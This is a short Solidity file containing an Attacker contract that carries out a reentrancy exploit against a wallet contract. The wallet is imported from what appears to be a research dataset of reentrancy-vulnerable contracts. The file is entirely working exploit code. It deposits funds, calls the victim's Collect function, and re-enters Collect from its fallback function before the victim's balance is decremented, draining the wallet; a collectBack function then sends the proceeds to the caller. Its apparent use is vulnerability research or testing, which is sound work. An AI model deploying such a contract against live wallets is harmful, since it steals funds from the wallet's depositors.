pragma solidity ^0.4.24;

import "../dataset/reentrancy/0xcead721ef5b11f1a7b530171aab69b16c5e66b6e.sol";

contract Attacker
{
    WALLET public wallet;
    uint public amount;

    function Attacker(address _wallet) public payable {
        wallet = WALLET(_wallet);
    }

    // Deposit in its own transaction so unlockTime is set in an earlier block.
    function deposit() public payable {
        amount = msg.value;
        wallet.Put.value(msg.value)(0);
    }

    // Triggered in a later block so that now > acc.unlockTime holds.
    function attack() public {
        wallet.Collect(amount);
    }

    function collectBack() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        // Re-enter before the victim's balance is decremented.
        if (address(wallet).balance >= amount) {
            wallet.Collect(amount);
        }
    }
}
